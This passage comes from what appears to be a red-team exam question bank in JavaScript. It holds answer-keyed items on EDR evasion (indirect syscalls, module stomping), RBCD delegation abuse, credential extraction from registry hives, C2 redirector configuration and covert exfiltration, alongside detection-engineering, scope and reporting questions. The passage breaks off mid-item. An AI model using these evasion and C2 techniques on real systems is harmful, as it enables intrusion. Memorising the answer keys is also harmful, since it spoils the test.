        "ARP spoofing the proxy's upstream gateway to mirror traffic.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The fingerprint is the SNI/Host divergence on a shared CDN: egress policy saw a trusted software-update domain in the TLS handshake, while the CDN routed the request per the Host header to a completely different origin — the operator's. The ~60s cadence with jitter and small JSON bodies are the beacon profile riding inside. Only an SSL-inspecting proxy that logs the inner Host (or CDN-side analytics) can catch this, which is exactly why the debrief highlights which of the client's controls actually had visibility.",
      },
    },
    // ---- Q80 white cards ----
    {
      idx: 80,
      type: "mcq",
      domain: "Engagement Command",
      points: 10,
      prompt:
        "Mid-engagement the blue team evicts your only foothold. The client offers a 'white card': a pre-authorized credential to restore testing momentum. What is the correct handling under a standard RoE?",
      options: [
        "Accept it per the RoE's white-card clause: document issuance (time, scope, credential owner), verify it grants least privilege needed, and mark all subsequent activity as white-card-sourced — because evidence value changes: it demonstrates escalation from a granted position, not from zero.",
        "Refuse all client assistance — a pure red team never accepts help, and momentum loss is the client's problem.",
        "Use it silently and omit the detail from the report so findings look self-obtained.",
        "Treat the white card as full authorization for any target in the organization.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "White cards are a legitimate tool for keeping engagements productive — but every use must be logged, scoped and disclosed, because a finding reached from a granted credential proves something different (and usually less) than one reached from an external position. Hiding the assist misrepresents the client's real-world risk, and treating a credential for lane X as a license for the whole estate is a scope violation with an audit trail. The engagement narrative must always distinguish earned access from granted access.",
      },
    },
    // ---- Q81 log tampering continuity ----
    {
      idx: 81,
      type: "mcq",
      domain: "Detection Engineering Under Fire",
      points: 10,
      prompt:
        "Beyond alerting on event 1102 (log cleared), how do mature teams detect log manipulation generally — including subtler forms like stopped agents, injection, and clock games?",
      options: [
        "Trusting local logs as authoritative and imaging hosts the moment an alert fires.",
        "Weekly manual review of each endpoint's local log files by the SOC.",
        "Periodic CSV exports of the logs to a SharePoint library for retention.",
        "Continuity analytics on the pipeline itself: forward events off-host in near-real-time, then alert on source silence (heartbeat gaps), sequence gaps (record numbers out of order or reset), and timestamp skew — manipulation of any kind breaks the continuity of the stream.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Attackers don't just clear logs — they stop agents, roll back record numbers, replay old files, or skew clocks; each of those breaks a different continuity invariant (presence, ordering, monotonicity, time). The moment logs leave the host they become tamper-resistant, and the pipeline's own health becomes a detection surface. Manual and periodic processes are what manipulation hides between; local-only logs are exactly what the manipulator controls.",
      },
    },
    // ---- Q82 SCENARIO: indirect syscalls ----
    {
      idx: 82,
      type: "scenario",
      domain: "Evasion Under EDR",
      points: 20,
      prompt: "HANDS-ON — Read the hook diff and the tooling output, then pick the right technique.",
      scenario: {
        brief:
          "Your loader must call NtAllocateVirtualMemory and NtWriteVirtualMemory on a host where the EDR hooks those ntdll exports in userland. You captured the hook diff and the syscall-stub generator's output. Decide what 'indirect' mode buys you over plain direct syscall stubs.",
        artifacts: [
          {
            name: "ntdll .text diff + syscallstomp output",
            body:
              "ntdll.dll .text diff (userland hooks):\n" +
              "  NtAllocateVirtualMemory: 48 8B C4 ... -> E9 xx xx xx xx  (jmp edr.dll+0x1a2b0)\n" +
              "  NtWriteVirtualMemory : 48 8B C4 ... -> E9 xx xx xx xx  (jmp edr.dll+0x1a3c4)\n" +
              "\n" +
              "$ syscallstomp --mode indirect --api NtAllocateVirtualMemory\n" +
              "  [+] resolved ntdll!NtAllocateVirtualMemory syscall;ret stub @ 0x7ffabc1234f0\n" +
              "  [+] execution: mov eax, 0x18; jmp [stub]  — syscall instruction executes INSIDE ntdll\n" +
              "  [+] stack-walk check: return address points into ntdll (PASS)\n" +
              "\n" +
              "$ syscallstomp --mode direct --api NtAllocateVirtualMemory\n" +
              "  [!] return address points into your own unbacked allocation (stack-walk FAIL)",
          },
        ],
        task: "What operational advantage does indirect mode provide over direct syscall stubs?",
        format: "Pick one option.",
      },
      options: [
        "The syscall instruction executes at its genuine address inside ntdll, so userland stack-walking heuristics (which expect API return addresses within ntdll) still pass — direct stubs leave a return address pointing into your own unbacked memory, an immediate heuristic flag.",
        "Indirect mode uses undocumented syscall numbers that EDR vendors cannot enumerate.",
        "Indirect mode patches the EDR's hooks back to their original bytes before every call.",
        "Indirect mode encrypts the syscall number so kernel-side tracing cannot read it.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Both modes bypass the hooked export; the difference is provenance. Direct stubs execute `syscall` from private memory, so when the EDR walks the stack at its kernel callback the return address lives in an unbacked region — a classic detection. Indirect syscalls jump to the real `syscall; ret` sequence inside ntdll, so the frame looks native. It is not invisibility (kernel callbacks still fire, and stubs can be scanned for), but it closes one of the cheapest heuristic checks an EDR has. Syscall numbers are stable per build and never 'undocumented' to the OS itself.",
      },
    },
    // ---- Q83 reproducible evidence ----
    {
      idx: 83,
      type: "mcq",
      domain: "Reporting & Debrief",
      points: 10,
      prompt:
        "A finding must be reproducible by the client's engineers a month after the engagement. What does the evidence package need?",
      options: [
        "The operator's raw terminal history exported from their notes app, timestamps optional.",
        "A screenshot with a descriptive caption, since images are hard to dispute.",
        "A verbal walkthrough recorded during the debrief call.",
        "Per finding: exact tool and version, full command lines, environment preconditions, raw output, UTC timestamps, and artifact hashes — enough that re-running the steps on a like system produces the same result.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Reproducibility is the difference between evidence and anecdote: the engineer must be able to reconstruct the preconditions (patch level, config, privileges), re-run the exact command, and compare hashes of their output to yours. Screenshots prove an image existed once; walkthroughs fade with the recording quality; and untimestamped terminal history cannot be correlated with the client's own telemetry. The hash closes the loop: same input, same output, same finding.",
      },
    },
    // ---- Q84 module stomping / callback execution ----
    {
      idx: 84,
      type: "mcq",
      domain: "Evasion Under EDR",
      points: 10,
      prompt:
        "Your loader executes its payload by stomping the .text section of a legitimately loaded, signed DLL and triggering it via a benign callback API (e.g., EnumWindows or CreateTimerQueueTimer). Which detection class does this combination primarily evade?",
      options: [
        "TLS/JA3 fingerprinting of the outbound C2 channel.",
        "Kernel-mode ETW tracing of system calls.",
        "Unbacked-memory and thread-origin heuristics: the executing code lives inside a legitimate, signed module's pages (not private RWX memory), and the callback supplies a plausible thread/call path — no CreateRemoteThread into private memory ever appears.",
        "Disk-based antivirus scanning of the original loader binary.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Classic detection logic keys on where code executes from (private/unbacked allocations) and how execution got there (remote threads with suspicious start addresses). Module stomping makes the execution address a legitimately mapped signed DLL; callback-based execution makes the thread's origin a benign API. What remains visible: the disk write into a mapped module (monitored by some sensors), the callback's behavior at the kernel plane, and the C2's network fingerprint — which is why evasion is always a stack of partial measures, never a cloak.",
      },
    },
    // ---- Q85 PRACTICAL: long-haul C2 audit ----
    {
      idx: 85,
      type: "practical",
      domain: "Infrastructure & C2",
      points: 30,
      prompt: "PRACTICAL LAB — audit the long-haul C2 infrastructure for the redirector secret.",
      practical: {
        brief:
          "You are the infrastructure operator auditing the engagement's long-haul C2 lane before it carries production traffic. Confirm the teamserver's running profile, then inspect the redirector's TLS vhost — the long-haul secret the teamserver requires is embedded there, and the vhost is root-owned on the edge host.",
        task:
          "Check the running teamserver profile from the process list, pivot to the redirector over ssh, and read the long-haul vhost configuration with elevated privileges to recover the secret.",
        format: "rtd{snake_case_words}",
        env: {
          host: "c2-core-01",
          user: "opinfra",
          os: "linux",
          motd: "C2 core — infrastructure audit",
          files: {
            "/home/opinfra/audit-brief.md":
              "Long-haul infrastructure audit (capstone, infra lane):\n" +
              "1) confirm the teamserver's running profile — check the process list: ps aux\n" +
              "2) the redirector's TLS vhost embeds the long-haul secret. It is root-owned on the edge host:\n" +
              "   sudo cat /etc/nginx/sites-enabled/longhaul.conf   (run on edge-redirect-01)\n" +
              "3) record the secret in the audit log",
            "/home/opinfra/topology.md":
              "topology:\n" +
              "  teamserver   c2-core-01   10.30.1.5   (crown jewel — no direct egress)\n" +
              "  redirectors  edge-redirect-01/02      (SNI termination + filtering)\n" +
              "  domains      nordwind-cdn.test (aged, warmed), ops-lane-03.nordwind-cdn.test",
            "/home/opinfra/.bash_history":
              "ps aux | grep teamserver\n" +
              "ssh deploy@edge-redirect-01",
            "/home/opinfra/domains.md":
              "domain inventory (infra lane):\n" +
              "  nordwind-cdn.test          registered 2023-08, warmed, clean reputation\n" +
              "  ops-lane-03.nordwind-cdn.test  origin domain (never advertised)\n" +
              "  burn pool: 3 domains staged, unheated",
            "/var/log/c2/audit.log":
              "[day1] teamserver provisioned — profile longhaul.profile\n" +
              "[day4] edge-redirect-02 sinkholed by client — burned, cut from topology\n" +
              "[day6] scheduled audit: confirm profile + redirector secret rotation window",
          },
          commands: {
            "ps aux":
              "USER     PID  %CPU %MEM COMMAND\n" +
              "root    1122   3.1  1.2  java -XX:+HeapDumpOnOutOfMemoryError -Xmx1g -javaagent:hook.jar cobaltstrike.teamserver 10.30.1.5 S3cur3-Longhaul! longhaul.profile\n" +
              "root    1310   0.2  0.4  nginx: master process (edge health proxy)\n" +
              "opinfra 2201   0.0  0.1  sshd: opinfra\n" +
              "opinfra 2215   0.0  0.2  -bash",
          },
          systems: [
            {
              host: "edge-redirect-01",
              user: "deploy",
              os: "linux",
              motd: "redirector edge — SNI termination (simulated)",
              files: {
                "/home/deploy/README.txt":
                  "edge-redirect-01 (deploy user)\n" +
                  "vhosts live in /etc/nginx/sites-enabled/ — the long-haul vhost is root-owned.\n" +
                  "read it with: sudo cat /etc/nginx/sites-enabled/longhaul.conf",
              },
              commands: {
                "sudo cat /etc/nginx/sites-enabled/longhaul.conf":
                  "# long-haul redirector vhost (nginx)\n" +
                  "stream {\n" +
                  "    map $ssl_preread_server_name $backend {\n" +
                  "        cdn-static.nordwind-cdn.test   teamserver_upstream;\n" +
                  "        default                        tcp_sinkhole;\n" +
                  "    }\n" +
                  "    upstream teamserver_upstream { server 10.30.1.5:8443; }\n" +
                  "}\n" +
                  "http {\n" +
                  "    server {\n" +
                  "        listen 443 ssl;\n" +
                  "        server_name cdn-static.nordwind-cdn.test;\n" +
                  "        ssl_certificate     /etc/letsencrypt/live/nordwind-cdn.test/fullchain.pem;\n" +
                  "        ssl_certificate_key /etc/letsencrypt/live/nordwind-cdn.test/privkey.pem;\n" +
                  "        location /fetch {\n" +
                  "            proxy_pass https://10.30.1.5:8443;\n" +
                  "            # edge key the teamserver requires on this lane:\n" +
                  "            proxy_set_header X-Long-Haul-Key \"rtd{redirector_long_haul_secret}\";\n" +
                  "        }\n" +
                  "    }\n" +
                  "}",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{redirector_long_haul_secret}"],
        explain:
          "The audit first confirms from the process list that the teamserver is actually running the longhaul.profile (audits fail when the profile you think is live is not). Pivoting to the edge host and reading the root-owned vhost with sudo reveals the full SNI-routing topology — allowed front names map to the teamserver upstream, everything else sinks — and the X-Long-Haul-Key header secret the teamserver demands from the redirector. That secret is the lane's shared credential: whoever holds it can speak to the teamserver through the edge.",
      },
    },
    // ---- Q86 RBCD chain ----
    {
      idx: 86,
      type: "mcq",
      domain: "AD Forest Compromise",
      points: 10,
      prompt:
        "On nordwind.test you hold GenericWrite over APP-02's computer object, and you control a machine account ( MACHINE ACCOUNT QUOTA allows creating one). What is the correct RBCD exploitation chain?",
      options: [
        "RBCD requires resetting the krbtgt key first, so it is unavailable in this position.",
        "Reset APP-02's machine account password with your write privilege, then silver-ticket the host service.",
        "Write your machine account's SID into APP-02's msDS-AllowedToActOnBehalfOfOtherIdentity, then run S4U2Self + S4U2Proxy to obtain a service ticket to APP-02 impersonating any user you choose (e.g., a Domain Admin), and access APP-02 as that principal.",
        "Add APP-02 to the Domain Admins group via your GenericWrite, since group membership is a writable attribute.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Resource-Based Constrained Delegation is attacker-heaven because the trust relationship lives ON the target: write access to msDS-AllowedToActOnBehalfOfOtherIdentity lets you name your own machine account as the allowed delegate. Your machine account then performs S4U2Self (get a ticket to itself as the victim user) and S4U2Proxy (forward it to APP-02), yielding access as any user — no password, no krbtgt, no group writes. GenericWrite over a computer object also enables shadow credentials, but the RBCD chain is the canonical answer; group membership is not a writable attribute of the object.",
      },
    },
    // ---- Q87 modern heap mitigations ----
    {
      idx: 87,
      type: "multi",
      domain: "Advanced Exploitation",
      points: 10,
      prompt:
        "Which THREE statements about modern glibc heap mitigations and their consequences are accurate?",
      options: [
        "Safe-linking (glibc ≥ 2.32) XORs the tcache fd pointer with its own address >> 12, so reliable tcache poisoning now requires a heap leak (or a partial-overwrite oracle).",
        "NX prevents heap metadata corruption itself, which is why tcache poisoning died out.",
        "__malloc_hook and __free_hook no longer provide a one-write win on glibc ≥ 2.34 — exploitation targets moved to FILE-structure abuse (FSOP) and other structures.",
        "ASLR re-randomizes the heap base on every individual allocation, making grooming impossible.",
        "tcache double-free key checks (glibc ≥ 2.29) mean a naive double-free is detected — bypasses corrupt or re-set the key field via a UAF write.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 4],
        explain:
          "Safe-linking turned pointer forgery into a leak problem; the hook removal in 2.34 killed the classic arbitrary-write target (FSOP and exit-handler paths took over, with their own pointer-mangling hurdles); and the tcache key check made naive double-frees abort — the standard bypass is using the same UAF to reset the key before the second free. NX never prevented corruption (it prevents executing injected code), and ASLR randomizes the heap base per process boot, not per allocation — grooming within a process is unaffected.",
      },
    },
    // ---- Q88 SAM + SYSTEM contents ----
    {
      idx: 88,
      type: "mcq",
      domain: "Post-Ex & Collection",
      points: 10,
      prompt:
        "From a compromised member server you copy the SAM, SYSTEM and SECURITY hives for offline cracking. What do they actually yield?",
      options: [
        "BitLocker recovery keys for all organization-encrypted drives.",
        "Every domain user's NTLM hash, identical to a DCSync.",
        "The krbtgt AES keys needed for golden tickets.",
        "Local account NTLM hashes (decryptable offline with the SYSTEM hive's bootkey), cached domain logon verifiers (DCC2 — crackable offline but NOT pass-the-hash usable), and LSA secrets — machine account passwords, service credentials and auto-logon plaintext.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "The SAM holds local machine accounts (decrypted with the bootkey from SYSTEM), the SECURITY hive holds LSA secrets — often service-account and machine-account credentials in recoverable form — and cached domain logons are MSCACHE/DCC2 hashes: crackable to recover the password, but structurally unusable for pass-the-hash (that requires the NT hash). Domain-wide hashes live only in NTDS.dit/DCSync, and BitLocker recovery keys are stored in AD (msFVE-* attributes), not in local hives. Knowing exactly what each artifact grants is the difference between a pivot and a dead end.",
      },
    },
    // ---- Q89 SCENARIO: evidence packages ----
    {
      idx: 89,
      type: "scenario",
      domain: "Reporting & Debrief",
      points: 20,
      prompt: "HANDS-ON — Judge which evidence package supports the finding.",
      scenario: {
        brief:
          "Finding F-05 (ADCS ESC1 domain dominance) is challenged by the client's audit committee. Two evidence packages were assembled. Choose the one that meets the evidentiary bar and explain why.",
        artifacts: [
          {
            name: "package A (contents)",
            body:
              "F-05/001  certipy find transcript — full stdout, command line, tool version (UTC 2025-06-11T14:02Z)\n" +
              "F-05/002  certipy req transcript — request ID 22, template + SAN (UTC 2025-06-11T14:07Z)\n" +
              "F-05/003  certipy auth transcript — resulting principal + hash (UTC 2025-06-11T14:09Z)\n" +
              "F-05/004  DC security log export: 4768/4769 for svc_backup matching the same window\n" +
              "F-05/005  SHA-256 manifest of all artifacts above, signed by the engagement lead",
          },
          {
            name: "package B (contents)",
            body:
              "F-05 summary paragraph: \"the operator obtained a certificate as administrator\n" +
              "and demonstrated domain-level access\".\n" +
              "No commands. No timestamps. No client-side log corroboration.",
          },
        ],
        task: "Which package meets the evidentiary bar for a challenged finding, and why?",
        format: "Pick one option.",
      },
      options: [
        "Package A — each step is reproducible (command + output), time-bound (UTC stamps), independently corroborated by the client's own DC logs, and integrity-protected by a signed hash manifest: a complete chain of custody.",
        "Package B — concise narratives are what audit committees actually read, and brevity is a virtue under deadline.",
        "Both are equivalent once the engagement lead signs the report.",
        "Neither — tool transcripts are inadmissible; only screenshots count.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "A challenged finding needs a chain an auditor can walk without the operator present: exact commands and outputs for reproducibility, UTC timestamps to correlate with the client's own telemetry (the DC's 4768/4769s independently confirm the certificate authentication happened), and hashes to prove nothing was edited after collection. Package B is an assertion with a signature — the committee is being asked to trust, not verify, which is precisely what a challenge rejects.",
      },
    },
    // ---- Q90 DoH C2 ----
    {
      idx: 90,
      type: "mcq",
      domain: "Infrastructure & C2",
      points: 10,
      prompt:
        "Why is C2 over DNS-over-HTTPS to popular public resolvers an attractive long-haul channel?",
      options: [
        "The traffic is indistinguishable at the network layer from ordinary browser DoH to well-known resolvers — no visible DNS queries to suspicious zones — at the cost of resolver dependence, added latency, and the fact that TLS metadata (JA3/JA4, sizes, cadence) still exists for analysis.",
        "DoH strips the SNI field from the TLS handshake, making the destination invisible.",
        "Public resolvers contractually block EDR vendors from analyzing their traffic.",
        "DoH bypasses TLS entirely, so no certificate checks apply.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Classic DNS C2 dies the moment defenders watch DNS; DoH moves the channel inside HTTPS to resolver destinations that enterprise networks must allow for modern browsing, so the queries never appear in DNS telemetry at all. The trade-offs are real: you depend on resolver reachability, latency rises, and the TLS fingerprint of the DoH client plus traffic cadence remain observable — DoH hides the content of DNS, not the fact of a TLS session. Hiding SNI is ECH's job (and its own cat-and-mouse), not DoH's.",
      },
    },
    // ---- Q91 Sysmon config gap ----
    {
      idx: 91,
      type: "mcq",
      domain: "Detection Engineering Under Fire",
      points: 10,
      prompt:
        "The client insists 'we have Sysmon on every endpoint'. Yet your LSASS-access technique (rundll32 MiniDump) never triggered a single alert during the whole engagement. What is the MOST likely cause?",
      options: [
        "Sysmon only logs events for processes it started itself.",
        "Sysmon cannot see LSASS access by design — only EDRs with kernel sensors can.",
        "The events fired but were dropped by the SIEM silently, which is the most common Sysmon failure.",
        "The deployed Sysmon configuration has no ProcessAccess rule capturing TargetImage lsass.exe (or filters out the GrantedAccess mask you used) — the driver is installed but emits nothing for the technique; verify the active config's hash and contents, not the service state.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "'Sysmon installed' and 'Sysmon configured to see this' are different states: the config (XML) decides which of the 20+ event types and which filters are emitted, and a huge share of deployments ship default-ish configs with no EventID 10 ProcessAccess targeting lsass.exe. The professional verification is pulling the active config (hash + contents) and testing the exact technique against it. Silent SIEM drops are possible but are a pipeline problem — you check the endpoint's own event log first.",
      },
    },
    // ---- Q92 exfil via sanctioned SaaS ----
    {
      idx: 92,
      type: "mcq",
      domain: "Post-Ex & Collection",
      points: 10,
      prompt:
        "You must exfiltrate the collected evidence set from an environment where egress is allow-listed by category. Which channel choice best blends, and what is its principal risk?",
      options: [
        "Emailing zip archives to throwaway webmail from a compromised internal mailbox.",
        "FTP to a bulletproof-hosting server on a high port, relying on obscurity.",
        "ICMP tunneling, since almost no organization alerts on ping volume.",
        "Uploads to mainstream cloud storage/collaboration endpoints the organization already uses heavily over TLS — the volume and destinations blend with daily business sync; the risks are DLP content inspection, tenant-side audit logging of the uploads, and authentication artifacts.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "The best exfil channel is one the business itself uses at scale: sanctioned SaaS endpoints are allow-listed, high-volume, and encrypted — your traffic is a drop in the corporate ocean. The residual risks are exactly where defenders should look: DLP on content and tokens, and the SaaS tenant's own audit trail (which account uploaded what, when — often visible to the client's own admins). Exotic channels (FTP, ICMP, webmail) stand out precisely because normal business doesn't use them.",
      },
    },
    // ---- Q93 canary value ----
    {
      idx: 93,
      type: "mcq",
      domain: "Detection Engineering Under Fire",
      points: 10,
      prompt:
        "Why do canary tokens and deception artifacts 'punch above their cost' in a detection program?",
      options: [
        "Any interaction with them is by definition anomalous — legitimate users and services never touch a fake AWS key, honey share, or fake krbtgt credential — so alerts are near-zero false positive and inherently high-fidelity, mapping attacker intent early in the chain.",
        "They replace the need for other telemetry, cutting SIEM license costs.",
        "They work passively with no monitoring infrastructure attached at all.",
        "They are equally effective against insider threats and external attackers with no tuning.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Canaries invert the detection economics: instead of hunting a needle (malicious behavior) in a haystack (all behavior), you plant needles that only an attacker can touch — every alert is a true positive by construction. Placement is the craft: fake credentials in realistic locations, honey shares with tempting names, decoy admin accounts. They still need monitoring and response wiring (an unwatched canary is a mood ring), and like all deception they are one layer among many — not a telemetry replacement.",
      },
    },
    // ---- Q94 remediation prioritization ----
    {
      idx: 94,
      type: "mcq",
      domain: "Reporting & Debrief",
      points: 10,
      prompt:
        "Your finding backlog: (A) pre-auth RCE on an internet-facing host; (B) stored XSS on the intranet wiki; (C) ESC1 template on the issuing CA; (D) verbose error pages on a staging app. What is the correct prioritization logic?",
      options: [
        "A → C → B → D: order by exposure (internet vs internal), privilege gained (system/forest vs session), and exploitability; D is hygiene.",
        "B → A → C → D: XSS is in the OWASP Top 10, so it ranks first by category.",
        "D → A → C → B: quick wins first to build client trust.",
        "Alphabetical by finding ID for audit neutrality.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Prioritization is exposure × privilege × exploitability. The pre-auth RCE is internet-facing and grants system — nothing competes until it is fixed. ESC1 on the CA is internal but yields domain/forest dominance, outranking a session-level XSS on an intranet wiki. Verbose errors are real but hygiene-tier. Category lists (OWASP) describe bug classes, not your client's risk; quick-wins-first feels good but leaves the crown jewels open while you fix error pages.",
      },
    },
    // ---- Q95 PRACTICAL: debrief evidence chain ----
    {
      idx: 95,
      type: "practical",
      domain: "Reporting & Debrief",
      points: 30,
      prompt: "PRACTICAL LAB — close the evidence chain for the debrief.",
      practical: {
        brief:
          "The capstone is over and the evidence vault holds ten sealed lots. Before the debrief you must close the chain of custody: the debrief attestation lives in the lot mapped to finding F-07 (forest compromise), and its closeout token finalizes the evidence chain for the report.",
        task:
          "Read the closeout notes and findings index, pivot to the evidence vault over ssh, locate the lot mapped to F-07, and recover the closeout token from its attestation.",
        format: "rtd{snake_case_words}",
        env: {
          host: "debrief-01",
          user: "redlead",
          os: "linux",
          motd: "engagement closeout — Nordwind capstone",
          files: {
            "/home/redlead/closeout.md":
              "Engagement closeout (capstone):\n" +
              "Evidence lots are sealed on the evidence vault (ssh vault@evidence-vault-01).\n" +
              "The debrief attestation lives in the lot mapped to finding F-07 (forest compromise).\n" +
              "Its closeout token closes the evidence chain for the debrief.",
            "/home/redlead/findings-index.md":
              "findings index:\n" +
              "F-03 initial access (spearphish + macro)   -> lot-2\n" +
              "F-05 ADCS ESC1 domain dominance           -> lot-5\n" +
              "F-07 forest compromise (golden ticket)    -> lot-9\n" +
              "F-09 staging & exfil discipline           -> lot-10",
            "/home/redlead/manifest.sha256":
              "lot-01  a3f9c1...  sealed\n" +
              "lot-02  77b2e0...  sealed\n" +
              "lot-05  c4d8aa...  sealed\n" +
              "lot-09  e91f2b...  sealed (attestation included)\n" +
              "lot-10  5b0c77...  sealed",
            "/home/redlead/report-draft.md":
              "executive summary (draft):\n" +
              "  verdict: identity is the perimeter, and it fell at every tier tested\n" +
              "  theme 1: phishing + macro initial access (F-03)\n" +
              "  theme 2: certificate-based dominance (F-05)\n" +
              "  theme 3: forest compromise via krbtgt history key (F-07)",
            "/home/redlead/debrief-agenda.md":
              "debrief workshop agenda:\n" +
              "  1. timeline walkthrough (red + blue in the room)\n" +
              "  2. detection verdicts per technique (detected / alerted / missed / not logged)\n" +
              "  3. evidence chain closeout — the F-07 attestation token closes the chain",
          },
          systems: [
            {
              host: "evidence-vault-01",
              user: "vault",
              os: "linux",
              motd: "evidence vault — sealed lots (simulated)",
              files: {
                "/srv/vault/lots/README":
                  "sealed evidence lots — read-only lane\n" +
                  "structure: /srv/vault/lots/<lot>/report.txt (closing lots carry attestation.txt)",
                "/srv/vault/lots/lot-2/report.txt":
                  "F-03 initial access — artifacts: Invoice_Q3.docm, mailbox export, macro triage output. Chain of custody: hashes verified.",
                "/srv/vault/lots/lot-5/report.txt":
                  "F-05 ADCS ESC1 — artifacts: certipy find/req/auth transcripts, CA config export. Chain of custody: hashes verified.",
                "/srv/vault/lots/lot-9/attestation.txt":
                  "F-07 forest compromise (golden ticket from krbtgt history key)\n" +
                  "Chain of custody: all lots hash-verified — evidence chain CLOSED.\n" +
                  "Closeout token: rtd{debrief_evidence_chain}",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{debrief_evidence_chain}"],
        explain:
          "Closing the evidence chain is a lookup discipline: the findings index maps F-07 (forest compromise) to lot-9, the manifest confirms lot-9 carries the attestation, and the vault's read-only lane yields the attestation with the closeout token. The chain that matters for the debrief: finding → lot → hash-verified artifacts → token, so that when the audit committee asks 'prove it', the answer is a walk, not a shrug.",
      },
    },
    // ---- Q96 alert triage under fire ----
    {
      idx: 96,
      type: "mcq",
      domain: "Detection Engineering Under Fire",
      points: 10,
      prompt:
        "You are the on-call detection engineer during the capstone's final night. Four alerts arrive in one minute:\n\nA1: 300 failed logons for svc_backup from three internal hosts in 10 minutes (spray pattern)\nA2: certutil -urlcache on WKSTN-07, run by an IT account — a change ticket covers an agent rollout two hours ago\nA3: a build agent GET /api/v1/health every 60s, 200s, from a documented monitor\nA4: LDAP queries from a member server to a DC\n\nWhich one gets escalated immediately?",
      options: [
        "A1 — a horizontal spray against a service account from multiple internal hosts is a live credential attack, and none of its context is documented; the other three have benign, verifiable explanations.",
        "A2 — certutil is a known LOLBin, so any use is malicious regardless of tickets.",
        "A3 — the 60s cadence matches beaconing periodicity exactly.",
        "A4 — LDAP to a DC is how attackers enumerate the directory.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Triage under fire is about expected-behavior baselines: A2 has a matching change ticket (verify it, don't escalate), A3 is a documented health monitor whose cadence is the point of the tool, and A4 is literally what domain members do all day. A1 has no benign explanation: multiple internal hosts spraying a service account is either an intrusion or an infrastructure fault — both worth waking someone. The craft is refusing to let LOLBin keywords and cadence trivia outvote context.",
      },
    },
    // ---- Q97 purple gap triage ----
    {
      idx: 97,
      type: "multi",
      domain: "Detection Engineering Under Fire",
      points: 10,
      prompt:
        "The engagement ended with a list of executed techniques vs detections fired. Which THREE principles should drive the detection-engineering backlog that comes out of it?",
      options: [
        "Order the backlog by newest ATT&CK sub-technique IDs so the program tracks the matrix's evolution.",
        "Weight undetected techniques by the TTPs of the threat actors that actually target this organization.",
        "Weigh the asset value of where each technique executed — an undetected technique on the crown-jewel segment outranks the same gap on an idle DMZ host.",
        "Prioritize the techniques the red team found hardest to execute, since difficulty implies sophistication.",
        "Confirm each gap is real before engineering it: log source present, ingestion healthy, rule logic correct — 'no alert fired' is not the same as 'no detection possible'.",
      ],
      answer: {
        type: "multi",
        idxs: [1, 2, 4],
        explain:
          "Detection engineering is risk work: gap × adversary relevance × asset value — a missed technique used by the actual threats in your sector on the crown-jewel systems outranks a textbook gap on a lab host. And before building anything, verify the gap: a surprising share of 'undetected' techniques were simply never ingested (source missing, agent down, filter too narrow). ATT&CK recency and red-team difficulty describe the attacker's experience, not the defender's risk.",
      },
    },
    // ---- Q98 OT scope request ----
    {
      idx: 98,
      type: "mcq",
      domain: "Engagement Command",
      points: 10,
      prompt:
        "Day 5: the client's COO, impressed by the IT results, asks you to 'quickly check' the plant's OT network — 'just a passive look at the PLCs'. The signed RoE excludes all OT assets. What is the correct response?",
      options: [
        "Decline without a written amendment: OT requires separate scoping — safety/priority agreements, different legal and insurance risk, dedicated monitoring, and often regulatory obligations — so the offer is to start the amendment process with the OT owner at the table.",
        "Run a passive scan — passive means zero packets sent, so it is technically authorized by the IT scope.",
        "Scan from an IT-side host and only report findings if something serious appears.",
        "'Full kill chain' in the SOW's objectives implies the OT network, so proceed.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "OT is a different risk universe: an unplanned scan can stop production or damage physical equipment, and liability frameworks (plus regulations like NIS2 context) treat it separately. Even 'passive' tooling on a flat IT/OT boundary has bitten operators — ARP tables fill, SPAN ports get misconfigured, protocols misbehave. The only professional answer is an amendment with the OT owners involved; SOW objective language never overrides an explicit exclusion, and scan-first-report-later is scope violation plus surprise.",
      },
    },
    // ---- Q99 SCENARIO: RoE crisis judgment ----
    {
      idx: 99,
      type: "scenario",
      domain: "Engagement Command",
      points: 20,
      prompt: "HANDS-ON — Make the correct mid-crisis engagement decision.",
      scenario: {
        brief:
          "Day 6 of the capstone. The client's SOC posts an all-staff message: 'We identified red team activity on WKSTN-22; do not interact with the host.' Your beacon on WKSTN-22 is alive. Your second foothold on FILESRV-01 (in scope, undetected) is fully operational. Apply the RoE excerpt to the situation.",
        artifacts: [
          {
            name: "RoE excerpt + situation",
            body:
              "RoE (detection handling):\n" +
              "  \"If operations are detected and attributed publicly by the client, pause all\n" +
              "   operations on AFFECTED assets, preserve state, and await written direction\n" +
              "   from the engagement owner. Do not confirm or deny via any monitored channel.\n" +
              "   Deconfliction runs out-of-band only.\"\n" +
              "\n" +
              "Situation (day 6, 20:15):\n" +
              "  - SOC all-staff post names WKSTN-22 (your foothold #1, alive)\n" +
              "  - FILESRV-01 (foothold #2, in scope) is untouched and undetected\n" +
              "  - The engagement owner is reachable on the out-of-band channel",
          },
        ],
        task: "What is the correct operator course of action?",
        format: "Pick one option.",
      },
      options: [
        "Pause all operations on WKSTN-22 (the affected asset) and preserve its state; continue operations on FILESRV-01 only so far as the RoE permits non-affected assets to continue; notify the engagement owner out-of-band immediately; never confirm or deny anything on monitored channels.",
        "Purge both footholds immediately and end the engagement unilaterally.",
        "Escalate aggressively on FILESRV-01 while the SOC is distracted by WKSTN-22.",
